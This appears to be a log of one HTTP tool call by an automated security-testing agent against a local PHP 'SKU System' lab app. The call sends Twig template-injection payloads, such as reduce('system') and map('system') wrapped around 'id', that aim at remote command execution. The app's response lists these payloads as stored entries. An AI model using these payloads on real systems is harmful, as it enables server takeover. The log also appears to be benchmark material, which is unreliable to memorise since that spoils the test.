# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Call ID**: 3EP4lus7fQ1qOnSsutCwnfh0oWO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: sku={{['id','']|reduce('system')}}&name=ssti_reduce_test&description=test
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_add.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_add.php)
[info] redirect #1 [302] -> sku_system.php
[info] request packet (222 bytes):
GET /sku_system.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:8081/sku_add.php


[info] remote 127.0.0.1:8081 is open
[info] dns: 149ns, connect: 124.785µs, server: 20.888305ms, total: 21.43051ms
[info] response: HTTP/1.1 200 OK (body size: 3933)
[info] request packet [size:222] saved to /home/djx/yakit-projects/temp/http-request-4003479053.txt
[info] response packet [size:4132] saved to /home/djx/yakit-projects/temp/http-response-2242132622.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-2428362392.txt
[info] response packet (4132 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 15:03:44 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3933

<!DOCTYPE html>
<html>
<head>
    <title>SKU System</title>
</head>
<body>
    <h1>SKU System</h1>
    <table border="1">
        <thead>
            <tr>
                <th>ID</th>
                <th>SKU</th>
                <th>Name</th>
                <th>Description</th>
                <th>Details</th>
                <th>Actions</th>
            </tr>
        </thead>
        <tbody>
                            <tr>
                    <td>1</td>
                    <td>test_sku</td>
                    <td>test_name</td>
                    <td>test_desc</td>
                    <td><a href="sku_product_detail.php?id=1">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="1">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>2</td>
                    <td>{{7*7}}</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=2">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="2">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>3</td>
                    <td>{{[&#039;id&#039;]|map(&#039;system&#039;)|join}}</td>
                    <td>rce_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=3">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="3">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>4</td>
                    <td>{{[&#039;id&#039;]|filter(&#039;system&#039;)}}</td>
                    <td>ssti_filter_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=4">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="4">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>5</td>
                    <td>{{[&#039;id&#039;,&#039;&#039;]|reduce(&#039;system&#039;)}}</td>
                    <td>ssti_reduce_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=5">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="5">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                    </tbody>
    </table>
    <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
